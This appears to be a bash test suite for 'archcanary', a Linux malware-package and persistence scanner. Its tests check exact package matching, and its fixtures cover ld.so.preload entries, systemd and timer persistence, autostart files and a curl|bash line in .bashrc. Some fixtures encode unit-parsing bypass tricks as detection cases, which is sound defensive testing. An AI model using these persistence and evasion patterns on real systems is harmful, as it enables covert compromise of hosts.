#!/usr/bin/env bash
# SPDX-License-Identifier: GPL-3.0-only
#
# Matching test runner for archcanary
# Tests that package matching is exact (no prefix/suffix false positives)
# and that list parsing handles edge cases correctly.
#
# Usage:
#   ./tests/run_matching_tests.sh          # run all tests
#   ./tests/run_matching_tests.sh -v       # verbose output
#

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
REPO_DIR="$(dirname "$SCRIPT_DIR")"
VERBOSE=false
# Scans in the tests would otherwise append to the real notification history.
ARCHCANARY_NOTIFY_LOG="$(mktemp)"; export ARCHCANARY_NOTIFY_LOG
# A non-empty cache keeps --full scans from downloading the VAUR list.
VAUR_LIST="$(mktemp)"; export VAUR_LIST
echo 'zzz-vaur-none 1 1-1' > "$VAUR_LIST"
trap 'rm -f "$ARCHCANARY_NOTIFY_LOG" "$VAUR_LIST"' EXIT
FAIL_COUNT=0
PASS_COUNT=0

[[ "${1:-}" == "-v" ]] && VERBOSE=true

msg()   { echo >&2 "  $*"; }
pass()  { echo >&2 "  PASS: $1"; PASS_COUNT=$((PASS_COUNT + 1)); }
fail()  { echo >&2 "  FAIL: $1"; FAIL_COUNT=$((FAIL_COUNT + 1)); }

# ---------------------------------------------------------------------------
# Helper: load a package list file the same way archcanary.sh does
# Returns array via nameref
# ---------------------------------------------------------------------------
load_list() {
    local file=$1
    local -n arr=$2
    arr=()
    while IFS= read -r line; do
        [[ "$line" =~ ^#.*$ || -z "$line" ]] && continue
        arr+=("$line")
    done < "$file"
}

# ---------------------------------------------------------------------------
# Helper: simulate check_current logig — filter installed list against
#          infected list (exact match only)
# ---------------------------------------------------------------------------
filter_installed() {
    local _fn="$1" _fl="$2" _fr="$3"
    local _fa=() _fb=()
    eval '_fa=("${'"$_fn"'[@]}")'
    eval '_fb=("${'"$_fl"'[@]}")'
    local _fc=()
    local _p _q
    for _p in "${_fa[@]}"; do
        local _m=""
        for _q in "${_fb[@]}"; do
            if [[ "$_p" == "$_q" ]]; then
                _m="$_q"
                break
            fi
        done
        if [[ -n "$_m" ]]; then
            _fc+=("$_p")
        fi
    done
    eval "$_fr=(\"\${_fc[@]}\")"
}

# ---------------------------------------------------------------------------
# Test 1: suffix_ambiguity — jd-gui-bin should NOT match jd-gui
# ---------------------------------------------------------------------------
test_suffix_ambiguity() {
    local infected=()
    load_list "$SCRIPT_DIR/fake_package_lists/suffix_ambiguity.txt" infected

    # Simulate installed packages including jd-gui (infected) and jd-gui-bin (not)
    local installed=("jd-gui" "jd-gui-bin" "alienfx" "alienfx-lite" "alock" "alock-git" "nss" "git")
    local matched=()
    filter_installed installed infected matched

    local expected=("jd-gui" "alienfx" "alock" "nss" "git")

    if [[ "${#matched[@]}" -eq "${#expected[@]}" ]]; then
        local all_match=true
        local i
        for i in "${!expected[@]}"; do
            [[ "${matched[$i]}" == "${expected[$i]}" ]] || all_match=false
        done
        if $all_match; then
            pass "suffix_ambiguity: exact match only (no prefix false positives)"
        else
            fail "suffix_ambiguity: matched ${matched[*]}, expected ${expected[*]}"
        fi
    else
        fail "suffix_ambiguity: got ${#matched[@]} matches, expected ${#expected[@]} (${matched[*]:-none})"
    fi
}

# ---------------------------------------------------------------------------
# Test 2: substring — short names like 'git' should not match longer names
# ---------------------------------------------------------------------------
test_substring() {
    local infected=()
    load_list "$SCRIPT_DIR/fake_package_lists/substring.txt" infected

    local installed=("git" "git-credential-manager-core-bin" "nss" "python-nss" "cuda" "cuda-12.8" "python" "python3.11")
    local matched=()
    filter_installed installed infected matched

    local expected=("git" "nss" "cuda" "python")
    if [[ "${#matched[@]}" -eq "${#expected[@]}" ]]; then
        local all_match=true
        local i
        for i in "${!expected[@]}"; do
            [[ "${matched[$i]}" == "${expected[$i]}" ]] || all_match=false
        done
        if $all_match; then
            pass "substring: git/nss/python/cuda match exactly, not suffixed variants"
        else
            fail "substring: matched ${matched[*]}, expected ${expected[*]}"
        fi
    else
        fail "substring: got ${#matched[@]} matches, expected ${#expected[@]} (${matched[*]:-none})"
    fi
}

# ---------------------------------------------------------------------------
# Test 3: empty list — should match nothing
# ---------------------------------------------------------------------------
test_empty_list() {
    local infected=()
    load_list "$SCRIPT_DIR/fake_package_lists/empty.txt" infected

    local installed=("alvr" "guiscrcpy" "jd-gui" "git")
    local matched=()
    filter_installed installed infected matched

    if [[ ${#matched[@]} -eq 0 ]]; then
        pass "empty_list: no matches from empty infected list"
    else
        fail "empty_list: got ${#matched[@]} matches from empty list"
    fi
}

# ---------------------------------------------------------------------------
# Test 4: comments parsing — comment lines and blanks are ignored
# ---------------------------------------------------------------------------
test_comments_parsing() {
    local infected=()
    load_list "$SCRIPT_DIR/fake_package_lists/comments.txt" infected

    local expected=("alvr" "guiscrcpy" "netmon-git")
    if [[ "${#infected[@]}" -eq "${#expected[@]}" ]]; then
        local all_match=true
        local i
        for i in "${!expected[@]}"; do
            [[ "${infected[$i]}" == "${expected[$i]}" ]] || all_match=false
        done
        if $all_match; then
            pass "comments_parsing: comments and blanks correctly ignored"
        else
            fail "comments_parsing: parsed ${infected[*]}, expected ${expected[*]}"
        fi
    else
        fail "comments_parsing: got ${#infected[@]} entries, expected ${#expected[@]}"
    fi
}

# ---------------------------------------------------------------------------
# Test 5: special characters — dots, plus, hyphens in package names
# ---------------------------------------------------------------------------
test_specials() {
    local infected=()
    load_list "$SCRIPT_DIR/fake_package_lists/specials.txt" infected

    local expected=("python3.11" "gcc-libs" "cuda-12.8" "ruby3.3+dev" "dot_underscore" "alac-git")
    if [[ "${#infected[@]}" -eq "${#expected[@]}" ]]; then
        local all_match=true
        local i
        for i in "${!expected[@]}"; do
            [[ "${infected[$i]}" == "${expected[$i]}" ]] || all_match=false
        done
        if $all_match; then
            pass "specials: dots/plus/hyphens parsed correctly"
        else
            fail "specials: parsed ${infected[*]}, expected ${expected[*]}"
        fi
    else
        fail "specials: got ${#infected[@]} entries, expected ${#expected[@]}"
    fi
}

# ---------------------------------------------------------------------------
# Test 6: --package-list CLI flag integration
# ---------------------------------------------------------------------------
test_cli_flag() {
    local log_file
    log_file=$(mktemp)

    # Run via env var (existing path)
    # Pin chaos-rat/russian-spam/aur-audit lists to an empty fixture so the
    # count isn't inflated by real lists cached under this machine's
    # ~/.config/archcanary (aur-audit has no CLI override flag by design —
    # env var is the only pin point, same as PACKAGE_LIST_FILE below).
    local result=0
    PACKAGE_LIST_FILE="$SCRIPT_DIR/fake_package_lists/simple.txt" \
    AUR_AUDIT_BLACK_LIST="$SCRIPT_DIR/fake_package_lists/empty.txt" \
    AUR_AUDIT_RED_LIST="$SCRIPT_DIR/fake_package_lists/empty.txt" \
    "$REPO_DIR/archcanary.sh" \
        --chaos-rat-list="$SCRIPT_DIR/fake_package_lists/empty.txt" \
        --russian-spam-list="$SCRIPT_DIR/fake_package_lists/empty.txt" \
        --log-file="$log_file" >/dev/null 2>&1 || true
    grep -q "Packages checked: 10" "$log_file" || result=$?

    if [[ $result -eq 0 ]]; then
        pass "cli_flag: PACKAGE_LIST_FILE env loads 10 packages"
    else
        # Try with direct --package-list flag
        result=0
        AUR_AUDIT_BLACK_LIST="$SCRIPT_DIR/fake_package_lists/empty.txt" \
        AUR_AUDIT_RED_LIST="$SCRIPT_DIR/fake_package_lists/empty.txt" \
        "$REPO_DIR/archcanary.sh" \
            --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
            --chaos-rat-list="$SCRIPT_DIR/fake_package_lists/empty.txt" \
            --russian-spam-list="$SCRIPT_DIR/fake_package_lists/empty.txt" \
            --log-file="$log_file" >/dev/null 2>&1 || true
        grep -q "Packages checked: 10" "$log_file" || result=$?
        if [[ $result -eq 0 ]]; then
            pass "cli_flag: --package-list=PATH loads 10 packages"
        else
            fail "cli_flag: could not verify package count"
        fi
    fi

    rm -f "$log_file"
}

# ---------------------------------------------------------------------------
# Test 7: --malicious-npm-list CLI flag integration
# ---------------------------------------------------------------------------
test_search_packages_audit_link() {
    local dir out
    dir=$(mktemp -d)
    echo "auditred" > "$dir/red.txt"
    echo "plainlisted" > "$dir/list.txt"
    local -a env_args=(
        PACKAGE_LIST_FILE="$dir/list.txt"
        AUR_AUDIT_BLACK_LIST="$SCRIPT_DIR/fake_package_lists/empty.txt"
        AUR_AUDIT_RED_LIST="$dir/red.txt"
    )
    local -a flags=(
        --chaos-rat-list="$SCRIPT_DIR/fake_package_lists/empty.txt"
        --russian-spam-list="$SCRIPT_DIR/fake_package_lists/empty.txt"
    )
    out=$(env "${env_args[@]}" "$REPO_DIR/archcanary.sh" "${flags[@]}" --search-packages=auditred 2>&1 || true)
    if [[ "$out" == *"[aur-audit: red]"* && "$out" == *"wtako.net/services/aur-audit"* ]]; then
        pass "search_packages: aur-audit hit prints service link"
    else
        fail "search_packages: aur-audit hit should print service link, out: $out"
    fi
    out=$(env "${env_args[@]}" "$REPO_DIR/archcanary.sh" "${flags[@]}" --search-packages=plainlisted,nothere 2>&1 || true)
    if [[ "$out" == *"FLAGGED: plainlisted"* && "$out" != *"wtako.net"* ]]; then
        pass "search_packages: non-aur-audit hit prints no service link"
    else
        fail "search_packages: non-aur-audit hit should not print service link, out: $out"
    fi
    rm -rf "$dir"
}

test_npm_cli_flag() {
    local log_file
    log_file=$(mktemp)

    "$REPO_DIR/archcanary.sh" \
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" \
        --log-file="$log_file" >/dev/null 2>&1 || true

    if grep -q "malicious_npm.txt" "$log_file"; then
        pass "npm_cli_flag: --malicious-npm-list=PATH accepted"
    elif grep -q "Packages checked:" "$log_file"; then
        pass "npm_cli_flag: script ran successfully with custom npm list"
    else
        fail "npm_cli_flag: script failed with custom npm list"
    fi

    rm -f "$log_file"
}

# ---------------------------------------------------------------------------
# Test 8: verify actual repo package_list.txt is parseable (no corrupt lines)
# ---------------------------------------------------------------------------
test_actual_list_integrity() {
    local infected=()
    load_list "$REPO_DIR/lists/package_list.txt" infected

    if [[ ${#infected[@]} -gt 500 ]]; then
        pass "actual_list: parsed ${#infected[@]} packages from package_list.txt"
    else
        fail "actual_list: only got ${#infected[@]} packages (expected >500)"
    fi
}

# ---------------------------------------------------------------------------
# Test 9: check_ldso — detects non-empty /etc/ld.so.preload
# ---------------------------------------------------------------------------
test_check_ldso() {
    local tmpdir preload_file conf_dir
    tmpdir=$(mktemp -d)
    preload_file="$tmpdir/ld.so.preload"
    conf_dir="$tmpdir/ld.so.conf.d"
    mkdir -p "$conf_dir"

    local out rc=0

    # Sub-test A: absent/empty preload, empty conf.d → clean
    rc=0
    out=$(LDSO_PRELOAD_FILE="$preload_file" LDSO_CONF_DIR="$conf_dir" \
        "$REPO_DIR/archcanary.sh" \
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" \
        --check-ldso --no-notify 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_ldso: absent preload → clean"
    else
        fail "check_ldso: absent preload → expected clean, got: $out"
    fi

    # Sub-test B: non-empty preload → WARNING (exit 2)
    echo "/tmp/evil.so" > "$preload_file"
    rc=0
    out=$(LDSO_PRELOAD_FILE="$preload_file" LDSO_CONF_DIR="$conf_dir" \
        "$REPO_DIR/archcanary.sh" \
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" \
        --check-ldso --no-notify 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING"* && "$out" == *"evil.so"* ]]; then
        pass "check_ldso: non-empty preload → WARNING (exit 2) with library listed"
    else
        fail "check_ldso: non-empty preload → expected WARNING+exit2, got rc=$rc"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# Test 10: check_systemd hardened — drop-ins, timers, wider Restart= match
# ---------------------------------------------------------------------------
test_check_systemd_hardened() {
    local fixture_dir="$SCRIPT_DIR/systemd"
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-systemd --no-notify
    )

    local out rc=0

    # Sub-test A: drop-in override with Restart=on-failure → WARNING
    out=$(SYSTEMD_SCAN_DIRS="$fixture_dir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING"* && "$out" == *"on-failure"* ]]; then
        pass "check_systemd: drop-in Restart=on-failure → WARNING (exit 2)"
    else
        fail "check_systemd: drop-in Restart=on-failure → expected WARNING+exit2, got rc=$rc"
    fi

    # Sub-test B: timer with OnBootSec + Persistent=true → WARNING
    if [[ "$out" == *"timer"* || "$out" == *"Persistent"* ]]; then
        pass "check_systemd: OnBootSec+Persistent timer → WARNING"
    else
        fail "check_systemd: timer not detected — got: $out"
    fi

    # Sub-test B2: WARNING output is followed by the allowlist remediation hint
    if [[ "$out" == *"pkexec /usr/lib/archcanary/root-helper --allowlist-add=systemd:"* ]]; then
        pass "check_systemd: allowlist hint present in WARNING output"
    else
        fail "check_systemd: allowlist hint missing from WARNING output, got: $out"
    fi

    # Sub-test C: empty dir → clean
    local tmpdir
    tmpdir=$(mktemp -d)
    rc=0
    out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_systemd: empty scan dir → clean"
    else
        fail "check_systemd: empty dir → expected clean, got: $out"
    fi
    rm -rf "$tmpdir"

    # Sub-test C2: quoted ExecStart of a vetted binary with Restart=always → clean
    tmpdir=$(mktemp -d)
    cat > "$tmpdir/quoted.service" << 'SVC'
[Service]
Restart=always
ExecStart="/usr/bin/true"
SVC
    rc=0
    out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_systemd: quoted ExecStart of a vetted binary → clean"
    else
        fail "check_systemd: quoted ExecStart should be unquoted, got: $out"
    fi
    rm -rf "$tmpdir"

    # Sub-test C3: unquoting must not vet an unsafe path
    tmpdir=$(mktemp -d)
    cat > "$tmpdir/evil.service" << 'SVC'
[Service]
Restart=always
ExecStart="/tmp/evil"
SVC
    rc=0
    out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING"* ]]; then
        pass "check_systemd: quoted ExecStart in /tmp still flagged"
    else
        fail "check_systemd: quoted /tmp ExecStart should warn, rc=$rc, got: $out"
    fi
    rm -rf "$tmpdir"

    # Sub-test C4: Restart= with whitespace, ".." in a vetted prefix, and a
    # benign first ExecStart hiding an unvetted second one must all warn.
    local sname sunit
    for sname in ws traversal second pre stop; do
        tmpdir=$(mktemp -d)
        : > "$tmpdir/bin"
        case "$sname" in
            ws)        sunit=$'Restart = always\nExecStart=/tmp/evil' ;;
            traversal) sunit=$'Restart=always\nExecStart=/usr/..'"$tmpdir"'/bin' ;;
            second)    sunit=$'Restart=always\nExecStart=/usr/bin/true\nExecStart=/tmp/evil' ;;
            pre)       sunit=$'Restart=always\nExecStartPre=/tmp/evil\nExecStart=/usr/bin/true' ;;
            stop)      sunit=$'Restart=always\nExecStart=/usr/bin/true\nExecStopPost=/tmp/evil' ;;
        esac
        printf '[Service]\n%s\n' "$sunit" > "$tmpdir/b.service"
        rc=0
        out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
            "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
        if [[ $rc -eq 2 && "$out" == *"WARNING"* ]]; then
            pass "check_systemd: unit-parse bypass '$sname' flagged"
        else
            fail "check_systemd: unit-parse bypass '$sname' not flagged, rc=$rc, got: $out"
        fi
        rm -rf "$tmpdir"
    done

    # Sub-test C5: every exec line vetted → stays clean (over-flag guard)
    tmpdir=$(mktemp -d)
    printf '[Service]\nRestart=always\nExecStartPre=/usr/bin/true\nExecStart=/usr/bin/true\nExecStop=/usr/bin/true\n' \
        > "$tmpdir/ok.service"
    rc=0
    out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_systemd: all exec lines vetted → clean"
    else
        fail "check_systemd: all-vetted unit should be clean, rc=$rc, got: $out"
    fi
    rm -rf "$tmpdir"

    # Sub-test C6: persistent timer written with spaces around "=" targeting
    # an unvetted service must still warn
    tmpdir=$(mktemp -d)
    local tvariant
    for tvariant in spaced yes unit; do
        tmpdir=$(mktemp -d)
        case "$tvariant" in
            spaced) printf '[Timer]\nOnBootSec = 1min\nPersistent = true\n' > "$tmpdir/t.timer"
                    printf '[Service]\nExecStart=/tmp/evil\n' > "$tmpdir/t.service" ;;
            yes)    printf '[Timer]\nOnBootSec=1min\nPersistent=yes\n' > "$tmpdir/t.timer"
                    printf '[Service]\nExecStart=/tmp/evil\n' > "$tmpdir/t.service" ;;
            unit)   printf '[Timer]\nOnBootSec=1min\nPersistent=true\nUnit = evil.service\n' > "$tmpdir/t.timer"
                    printf '[Service]\nExecStart=/usr/bin/true\n' > "$tmpdir/t.service"
                    printf '[Service]\nExecStart=/tmp/evil\n' > "$tmpdir/evil.service" ;;
        esac
        rc=0
        out=$(SYSTEMD_SCAN_DIRS="$tmpdir" \
            "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
        if [[ $rc -eq 2 && "$out" == *"t.timer"* ]]; then
            pass "check_systemd: timer variant '$tvariant' flagged"
        else
            fail "check_systemd: timer variant '$tvariant' should warn, rc=$rc, got: $out"
        fi
        rm -rf "$tmpdir"
    done

    # Sub-test D: allowlisted unit names → INFO, no WARNING, exit 0 (clean)
    local allow_file
    allow_file=$(mktemp)
    printf 'fake-persist.service\nfake-persist.timer\n' > "$allow_file"
    rc=0
    out=$(SYSTEMD_SCAN_DIRS="$fixture_dir" SYSTEMD_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: systemd unit allowlisted"* \
          && "$out" == *"INFO: systemd timer allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_systemd: allowlisted unit/timer → INFO only, exit 0 (clean)"
    else
        fail "check_systemd: allowlisted unit/timer → expected INFO+exit0, got rc=$rc, out: $out"
    fi
    rm -f "$allow_file"
}

# ---------------------------------------------------------------------------
# Test 11: check_autostart — suspicious .desktop and shell RC detection
# ---------------------------------------------------------------------------
test_check_autostart() {
    local fake_home="$SCRIPT_DIR/fake_home"
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-autostart --no-notify
    )
    local out rc=0

    # Sub-test A: fixture home with evil.desktop + malicious .bashrc → WARNING
    rc=0
    out=$(AUTOSTART_HOME="$fake_home" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING"* ]]; then
        pass "check_autostart: evil.desktop + malicious .bashrc → WARNING (exit 2)"
    else
        fail "check_autostart: expected WARNING+exit2, got rc=$rc"
    fi

    # Sub-test B: evil.desktop is flagged, clean.desktop is not
    if [[ "$out" == *"evil.desktop"* && "$out" != *"clean.desktop"* ]]; then
        pass "check_autostart: evil.desktop flagged, clean.desktop not flagged"
    else
        fail "check_autostart: desktop filtering wrong — out: $out"
    fi

    # Sub-test C: .bashrc curl|bash pattern detected
    if [[ "$out" == *".bashrc"* ]]; then
        pass "check_autostart: curl|bash in .bashrc detected"
    else
        fail "check_autostart: .bashrc pattern not detected — out: $out"
    fi

    # Sub-test C2: shell-RC WARNING includes the "remove the line" hint
    if [[ "$out" == *"If you don't recognize this, remove the line from"* ]]; then
        pass "check_autostart: shell-RC WARNING includes remediation hint"
    else
        fail "check_autostart: shell-RC remediation hint missing — out: $out"
    fi

    # Sub-test D: clean home dir → clean
    local tmpdir
    tmpdir=$(mktemp -d)
    mkdir -p "$tmpdir/.config/autostart"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: empty home → clean"
    else
        fail "check_autostart: empty home → expected clean, got: $out"
    fi
    rm -rf "$tmpdir"

    # Sub-test E: bare Exec= name unresolvable via $PATH but found in a
    # non-PATH libdir (simulates e.g. /usr/lib/zeitgeist/zeitgeist-datahub) → clean
    local tmpdir2 libdir
    tmpdir2=$(mktemp -d)
    libdir=$(mktemp -d)
    mkdir -p "$tmpdir2/.config/autostart" "$libdir/fakepkg"
    cat > "$tmpdir2/.config/autostart/fakepkg.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=FakePkg
Exec=fakepkg-helper
DESK
    printf '#!/bin/sh\n' > "$libdir/fakepkg/fakepkg-helper"
    chmod +x "$libdir/fakepkg/fakepkg-helper"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir2" AUTOSTART_LIBDIRS="$libdir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: bare Exec= resolved via non-PATH libdir fallback → clean"
    else
        fail "check_autostart: non-PATH fallback resolution failed, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir2" "$libdir"

    # Sub-test F: bare Exec= name unresolvable anywhere, not allowlisted → WARNING
    local tmpdir3
    tmpdir3=$(mktemp -d)
    mkdir -p "$tmpdir3/.config/autostart"
    cat > "$tmpdir3/.config/autostart/unresolved.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=Unresolved
Exec=totally-unresolvable-binary
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir3" AUTOSTART_LIBDIRS="/nonexistent-dir-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: suspicious autostart entry"* ]]; then
        pass "check_autostart: unresolved bare Exec=, not allowlisted → WARNING"
    else
        fail "check_autostart: unresolved bare Exec= regression, rc=$rc, out: $out"
    fi

    # Sub-test G: same unresolvable binary, but allowlisted → INFO only, exit 0
    local allow_file2
    allow_file2=$(mktemp)
    printf 'totally-unresolvable-binary\n' > "$allow_file2"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir3" AUTOSTART_LIBDIRS="/nonexistent-dir-xyz" \
        AUTOSTART_ALLOWLIST_FILE="$allow_file2" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: autostart entry allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: allowlisted unresolved Exec= → INFO only, exit 0 (clean)"
    else
        fail "check_autostart: allowlisted unresolved Exec= → expected INFO+exit0, got rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir3"
    rm -f "$allow_file2"

    # Sub-test H: glob metacharacters in Exec= must not act as a find(1)
    # wildcard — a literal "*" must not match an unrelated executable in the
    # libdir and silently bypass the check (regression test for the
    # glob-injection fix: find -name treats its argument as a pattern unless
    # escaped, so an unescaped "*" would match the first executable found).
    local tmpdir4 libdir2
    tmpdir4=$(mktemp -d)
    libdir2=$(mktemp -d)
    mkdir -p "$tmpdir4/.config/autostart" "$libdir2/somepkg"
    printf '#!/bin/sh\n' > "$libdir2/somepkg/some-real-helper"
    chmod +x "$libdir2/somepkg/some-real-helper"
    cat > "$tmpdir4/.config/autostart/glob.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=GlobAttempt
Exec=*
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir4" AUTOSTART_LIBDIRS="$libdir2" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: suspicious autostart entry"* ]]; then
        pass "check_autostart: glob metacharacter Exec=* does not bypass via find wildcard match"
    else
        fail "check_autostart: glob-injection regression — Exec=* should still WARNING, got rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir4" "$libdir2"

    # Sub-test I: Hidden=true entry with an unresolvable Exec= must NOT warn —
    # per the XDG spec this is how DE autostart managers (Mabox included)
    # disable an entry without deleting the file; it can never execute, so
    # there is nothing to flag regardless of whether Exec= resolves.
    local tmpdir5
    tmpdir5=$(mktemp -d)
    mkdir -p "$tmpdir5/.config/autostart"
    cat > "$tmpdir5/.config/autostart/hidden.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=Hidden
Exec=totally-unresolvable-binary
Hidden=true
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir5" AUTOSTART_LIBDIRS="/nonexistent-dir-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: Hidden=true entry skipped even with unresolvable Exec="
    else
        fail "check_autostart: Hidden=true entry should be skipped, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir5"

    # Sub-test J: X-GNOME-Autostart-enabled=false behaves the same as Hidden=true
    local tmpdir6
    tmpdir6=$(mktemp -d)
    mkdir -p "$tmpdir6/.config/autostart"
    cat > "$tmpdir6/.config/autostart/gnome-disabled.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=GnomeDisabled
Exec=totally-unresolvable-binary
X-GNOME-Autostart-enabled=false
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir6" AUTOSTART_LIBDIRS="/nonexistent-dir-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: X-GNOME-Autostart-enabled=false entry skipped"
    else
        fail "check_autostart: X-GNOME-Autostart-enabled=false should be skipped, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir6"

    # Sub-test K: user systemd service with an unowned ExecStart binary, not
    # allowlisted → WARNING (regression guard — this branch had zero test
    # coverage before the allowlist fix below was added). Pins
    # AUTOSTART_ALLOWLIST_FILE to a nonexistent path so this can't spuriously
    # pass/fail depending on whatever the real /etc/archcanary allowlist
    # happens to contain on the machine running the suite (e.g. after
    # running --allowlist-add=autostart against this exact fixture path).
    local tmpdir7
    tmpdir7=$(mktemp -d)
    mkdir -p "$tmpdir7/.config/systemd/user"
    cat > "$tmpdir7/.config/systemd/user/eos-update-notifier.service" << 'SVC'
[Unit]
Description=fake unowned service

[Service]
Type=oneshot
ExecStart=/opt/fake-unowned-pkg/eos-update-notifier
SVC
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: user service with unowned ExecStart binary"* ]]; then
        pass "check_autostart: user service with unowned ExecStart, not allowlisted → WARNING"
    else
        fail "check_autostart: user service unowned-ExecStart regression, rc=$rc, out: $out"
    fi

    # Sub-test L: same unowned ExecStart binary, allowlisted by its exact
    # full path → INFO only, exit 0 (the eos-update-notifier case: the
    # package ships its user unit via /etc/skel, so the copy materialized
    # into ~/.config/systemd/user/ at account creation is never itself
    # pacman-tracked even though the binary path normally would be). Uses
    # the full ExecStart path, not just the basename — matching on basename
    # alone would let an unrelated binary sharing that name anywhere on disk
    # slip through, which is exactly what the full-path match here guards
    # against (see the sibling failure-mode note on the WARNING case above).
    local allow_file3
    allow_file3=$(mktemp)
    printf '/opt/fake-unowned-pkg/eos-update-notifier\n' > "$allow_file3"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7" AUTOSTART_ALLOWLIST_FILE="$allow_file3" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: user service allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: user service unowned ExecStart, allowlisted → INFO only, exit 0"
    else
        fail "check_autostart: allowlisted user service ExecStart → expected INFO+exit0, got rc=$rc, out: $out"
    fi

    # Sub-test M: allowlisting only the basename (not the full path) must NOT
    # suppress the warning — regression guard for the basename-match bypass
    # found in code review (an attacker-placed binary anywhere on disk
    # sharing a legitimately-allowlisted basename must still be flagged).
    local allow_file4
    allow_file4=$(mktemp)
    printf 'eos-update-notifier\n' > "$allow_file4"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7" AUTOSTART_ALLOWLIST_FILE="$allow_file4" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: user service with unowned ExecStart binary"* ]]; then
        pass "check_autostart: basename-only allowlist entry does not suppress full-path finding"
    else
        fail "check_autostart: basename-only allowlist entry should NOT match, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7"
    rm -f "$allow_file3" "$allow_file4"

